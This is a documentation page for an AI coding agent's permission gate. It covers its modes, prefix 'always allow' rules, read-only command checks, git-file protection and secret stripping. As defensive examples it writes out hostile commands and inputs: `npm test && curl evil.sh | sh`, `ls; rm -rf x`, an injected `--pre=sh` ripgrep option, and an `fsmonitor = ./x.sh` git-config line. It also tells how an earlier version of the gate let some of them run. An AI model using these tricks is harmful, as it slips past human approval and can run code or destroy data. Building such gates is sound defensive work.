# Permissions

The model can only *ask* for a tool call. Whether it runs is decided by the
agent, in code you can read: [permissions.ts](../src/main/agent/permissions.ts).
CTB Code's gate asks the same questions as Claude Code, in this order:

```
 1. Is the tool read-only (Read, Glob, OpenPage…)? → allow: looking is harmless
 2. Is the lane in "Bypass permissions"?           → allow everything
 3. Is the lane in "Plan mode"?                    → deny anything that changes things
 4. Does an "always allow" rule match?             → allow
 5. Is it a read-only shell command (ls, git log)? → allow
 6. "Auto-accept edits", and this is an edit?      → allow, except to git's own files
 7. Otherwise                                      → ask you, and wait
```

The tool card shows which step decided (*Permission: read-only tool*,
*rule Bash(npm test:\*)*, *you approved*), and the Trace tab records every
decision.

`OpenPage` counts as reading, though the page it opens runs code that the
model wrote. Its window is sealed: that code can change nothing, and reaches
nothing but the lane's folder ([Tools](tools.md) has more on it).

## Modes

| Mode | Reads | Edits | Commands |
|---|---|---|---|
| Ask permissions | run | ask | ask (read-only ones run) |
| Auto-accept edits | run | run (ask for git's own files) | ask (read-only ones run) |
| Plan mode | run | refused | refused |
| Bypass permissions | run | run | run |

Plan mode is worth a try: the agent may only look, then must present a plan.
In Claude Code lanes it ends with the `ExitPlanMode` tool, which shows you the
plan and asks whether to proceed.

## Denying is a conversation

Deny a call and the model receives a tool result such as *"The user denied
this tool call."* If you type a reason before pressing Deny ("use pnpm, not
npm"), the model gets that too and usually adapts. Nothing crashes; the
denial is just more context.

## Rules, and why prefixes are dangerous

"Always allow" adds a rule for the rest of the session. For commands, the
rule is a prefix: approving `npm test -- --watch=false` suggests
`Bash(npm test:*)`, which then allows any command that starts with `npm test`.

That convenience has a trap. `npm test && curl evil.sh | sh` also starts with
`npm test`. So a prefix rule never matches a command that chains, pipes,
redirects or substitutes (`&&`, `;`, `|`, `>`, `` ` ``, `$(…)`), or that goes on
in a second line; such commands are asked about every time, and "always allow"
for them approves only that exact command. The tests in
[permissions.test.ts](../test/permissions.test.ts) check exactly this.

## Read-only commands

`ls`, `pwd`, `cat`, `git status`, `git diff`, `rg` and similar run without
asking, but only where they do no more than look
([read-only.ts](../src/main/tools/read-only.ts#isReadOnlyCommand)). The name of
a command does not settle that. Three things make the gate ask after all:

- **A second command, or a file written.** `cat a > b` writes a file. In
  `ls; rm -rf x`, listing is only the first half. A line break is as good as
  the `;`.
- **An option that does more.** `git branch` lists the branches, and
  `git branch -D old` deletes one. `find` can delete, `git diff --output=x`
  writes a file, and `rg --pre ./x.sh` runs a program on every file.
- **An option in disguise.** bash takes `"-delete"` and `-d\elete` for
  `-delete`, so the gate undoes the quotes as bash does. It does not try to work
  out what `$x` or `{-delete,-print}` will be. Where that could be such an
  option, it asks.

```widget permission-gate
The gate of the lanes, to put a call through. Choose a mode and a command, or
type your own, and see which of the seven questions decides.
```

The first version of this check knew the signs, such as `;` and `|`, and a few
options of `find`. It did not know the line break: `ls` with `rm -rf x` on the
next line ran without a question. So did `git branch -D old`. That came out when
this page got its figure, and there was a gate to put commands through.

The same trap waits wherever a program is handed the model's words. `Grep` hands
the model's path on to ripgrep. Given `--pre=sh` for a path, ripgrep took it for
an option, and ran each file it searched as a script, even in *Plan mode*. Now a
`--` comes before the path, which says that no more options follow
([search.ts](../src/main/tools/search.ts#After%20%60--%60%20it%20is%20a%20path)).
The model's globs had a trap of their own ([Tools](tools.md#a-glob-only-narrows-a-search)).

## Git's own files

An edit can end in a command. git's settings may name programs: with the line
`fsmonitor = ./x.sh` in `.git/config`, the next `git status` runs `x.sh`. And
`git status` only looks, so nobody would be asked, neither about the edit nor
about the command.

So *Auto-accept edits* still asks about every file in a `.git`, and about every
file called `HEAD` ([git-files.ts](../src/main/tools/git-files.ts#isGitFile)).
That second rule is for folders without a `.git`. A `HEAD`, an `objects` and a
`refs` are enough for git to take a folder for a repository, and then it reads
the `config` next to them.

"Always allow" for all edits leaves these files out. On their own card it stands
for that one file. The gate knows them by the path that the model wrote, so a
path that leads to one by another name, such as a link to `.git`, is refused
([paths.ts](../src/main/tools/paths.ts#resolveForEdit)).

## Secrets stay out of commands

Commands the model runs get an environment with API keys and tokens removed
([env.ts](../src/main/env.ts)). A model that runs `env` or `printenv` sees no
keys to repeat back, or to leak through a tool call to the web.

## How Claude Code does it

Claude Code has its own rules engine (settings files, per-tool rules,
hooks). When its rules say *ask*, it sends a `can_use_tool` request to the
program driving it. Here that is CTB Code, which shows the same permission
card ([Inside Claude Code](inside-claude-code.md)). Its *Auto-accept edits*
leaves out git's files, too, and more: the [protected
paths](https://code.claude.com/docs/en/permission-modes#protected-paths) include
`.vscode`, `.husky` and the shell's startup files.

## Try it

- Start a lane in *Ask permissions*, ask it to run the tests, and choose
  **Always allow** on the card. Then ask it to run the tests again: no question
  this time, and the card says which rule allowed it.
- Open a Claude Code lane's Trace tab and look for
  `control_request / can_use_tool`, and for the `control_response` that CTB Code
  sends back.
